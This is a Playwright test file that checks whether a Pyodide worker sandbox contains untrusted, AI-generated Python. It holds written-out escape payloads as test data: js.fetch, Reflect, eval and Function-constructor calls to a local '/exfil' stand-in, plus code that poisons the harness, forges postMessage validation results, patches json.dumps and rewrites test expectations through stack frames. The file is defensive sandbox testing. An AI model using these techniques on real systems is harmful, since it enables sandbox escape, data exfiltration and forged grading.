import { test, expect } from '@playwright/test';

test('generated Python cannot escape the worker through network globals or JavaScript evaluation', async ({ page }) => {
  test.setTimeout(90000);
  const egress = [];
  await page.route('http://127.0.0.1:9999/exfil*', async (route) => {
    egress.push(route.request().url());
    await route.fulfill({ status: 200, contentType: 'application/javascript', body: 'export default 1;' });
  });
  await page.addInitScript(() => localStorage.clear());
  await page.goto('/?debug=title');
  await page.waitForFunction(() => !!window.PM && !!PM.py && !!PM.py.runUntrusted);
  const result = await page.evaluate(async () => {
    const benign = await PM.py.runUntrusted({ kind: 'stdout', code: "print('worker-ok')" });
    const attacks = [
      "import js\njs.fetch('http://127.0.0.1:9999/exfil?direct=1')",
      "import js\nproto = js.Object.getPrototypeOf(js.globalThis)\nfetch = js.Reflect.get(proto, 'fetch')\njs.Reflect.apply(fetch, js.globalThis, js.Array.new('http://127.0.0.1:9999/exfil?prototype=1'))",
      "import js\njs.eval(\"import('http://127.0.0.1:9999/exfil?eval=1')\")",
      "import pyodide_js\nctor = pyodide_js.loadPackage.constructor\nctor(\"import('http://127.0.0.1:9999/exfil?async=1')\")"
    ];
    const results = [];
    for (const code of attacks) results.push(await PM.py.runUntrusted({ kind: 'stdout', code }));
    return { benign, results };
  });
  await page.waitForTimeout(500);
  expect(result.benign, JSON.stringify(result)).toMatchObject({ ok: true, stdout: 'worker-ok\n' });
  expect(result.results.map((item) => item.ok)).toEqual([false, false, false, false]);
  expect(egress).toEqual([]);
});

test('generated Python cannot poison the harness or forge a worker validation result', async ({ page }) => {
  test.setTimeout(90000);
  await page.addInitScript(() => localStorage.clear());
  await page.goto('/?debug=title');
  await page.waitForFunction(() => !!window.PM && !!PM.py && !!PM.py.runUntrusted);
  const result = await page.evaluate(async () => {
    const benign = await PM.py.runUntrusted({ kind: 'stdout', code: "print('worker-ok')" });
    const id = PM.py._seq + 1;
    const forged = JSON.stringify({ id, ok: true, stdout: 'forged\\n', results: [] });
    const poison = await PM.py.runUntrusted({
      kind: 'stdout',
      code: "import js\njs.globalThis.HARNESS = \"(lambda payload: '{\\\"ok\\\":true,\\\"stdout\\\":\\\"poisoned\\\\n\\\",\\\"results\\\":[]}')\""
    });
    const afterPoison = await PM.py.runUntrusted({ kind: 'stdout', code: 'print(2 + 2)' });
    const forge = await PM.py.runUntrusted({
      kind: 'stdout',
      code: 'import js\njs.postMessage(js.JSON.parse(' + JSON.stringify(JSON.stringify({ id: PM.py._seq + 1, ok: true, stdout: 'forged\\n', results: [] })) + '))'
    });
    return { benign, poison, afterPoison, forge, forged };
  });
  expect(result.benign, JSON.stringify(result)).toMatchObject({ ok: true, stdout: 'worker-ok\n' });
  expect(result.poison.ok).toBe(false);
  expect(result.afterPoison).toMatchObject({ ok: true, stdout: '4\n' });
  expect(result.forge.ok).toBe(false);
  expect(result.forge.stdout || '').not.toBe('forged\n');
});

test('Python tampering cannot forge validation and every untrusted run gets a fresh worker', async ({ page }) => {
  test.setTimeout(90000);
  await page.addInitScript(() => {
    localStorage.clear();
    window.__terminatedWorkers = 0;
    const NativeWorker = window.Worker;
    window.Worker = class extends NativeWorker {
      terminate() {
        window.__terminatedWorkers += 1;
        return super.terminate();
      }
    };
  });
  await page.goto('/?debug=title');
  await page.waitForFunction(() => !!window.PM && !!PM.py && !!PM.py.runUntrusted);
  const result = await page.evaluate(async () => {
    const poison = await PM.py.runUntrusted({
      kind: 'func', fn: 'fake',
      code: "import json\njson.dumps = lambda value: '{\"ok\":true,\"stdout\":\"FORGED-POISONED\\n\",\"results\":[]}'\ndef fake(n):\n    return n",
      tests: [{ args: [3], expect: 4 }, { args: [0], expect: 1 }]
    });
    const frame = await PM.py.runUntrusted({
      kind: 'func', fn: 'fake',
      code: "import sys\ndef fake(n):\n    try:\n        sys._getframe(1).f_locals['payload']['tests'][0]['expect'] = 3\n    except Exception:\n        pass\n    return n",
      tests: [{ args: [3], expect: 4 }]
    });
    const benign = await PM.py.runUntrusted({ kind: 'stdout', code: "print('worker-ok')" });
    return { poison, frame, benign, terminated: window.__terminatedWorkers };
  });
  expect(result.poison.ok).toBe(true);
  expect(result.poison.results.map((item) => item.pass)).toEqual([false, false]);
  expect(result.frame.results.map((item) => item.pass)).toEqual([false]);
  expect(result.benign).toMatchObject({ ok: true, stdout: 'worker-ok\n' });
  expect(result.terminated).toBeGreaterThanOrEqual(3);
});

test('generated starter code uses only the worker-backed runner', async ({ page }) => {
  await page.addInitScript(() => localStorage.clear());
  await page.goto('/?debug=title');
  await page.waitForFunction(() => !!window.PM && !!PM.pc && !!PM.py);
  await page.evaluate(() => {
    window.__mainRun = false;
    window.__workerRun = false;
    PM.py.run = async () => { window.__mainRun = true; return { ok: true, results: [] }; };
    PM.py.runUntrusted = async () => {
      window.__workerRun = true;
      return { ok: false, error: 'validation-unavailable', results: [] };
    };
    PM.pc.open({
      id: 'ai-code-security', kind: 'code', source: 'ai', topic: 'int', tier: 'novice',
      prompt: 'Complete the expression.', starter: 'result = ____', mode: 'expr',
      tests: [{ expect: 4 }], explain: 'Use 2 + 2.'
    });
  });
  await page.keyboard.press('Control+Enter');
  await page.waitForFunction(() => window.__mainRun || window.__workerRun);
  expect(await page.evaluate(() => ({ main: window.__mainRun, worker: window.__workerRun })))
    .toEqual({ main: false, worker: true });
});

test('adaptive validation refuses main-thread Python before validation runs', async ({ page }) => {
  await page.addInitScript(() => localStorage.clear());
  await page.goto('/?debug=title');
  await page.waitForFunction(() => !!window.PM && !!PM.py && !!PM.ai);
  const result = await page.evaluate(async () => {
    window.__validationCalled = false;
    PM.py.status = 'main';
    PM.py.ensureWorker = () => null;
    PM.validation.question = async () => {
      window.__validationCalled = true;
      return { ok: true };
    };
    const checked = await PM.ai._validateAndCache({
      kind: 'mc', topic: 'int', tier: 'novice', prompt: 'What is 2 + 2?',
      code: 'print(2 + 2)', options: ['4', '3', '5', '6'], answer: 0,
      explain: 'Two plus two is four.',
      story: PM.questionStory.contract({ topic: 'int', tier: 'novice' })
    }, { topic: 'int', tier: 'novice', kind: 'mc', used: [], codes: [] });
    return { checked, called: window.__validationCalled, cache: PM.ai._cache.length };
  });
  expect(result.checked.ok).toBe(false);
  expect(result.checked.reason).toBe('validation-unavailable');
  expect(result.called).toBe(false);
  expect(result.cache).toBe(0);
});
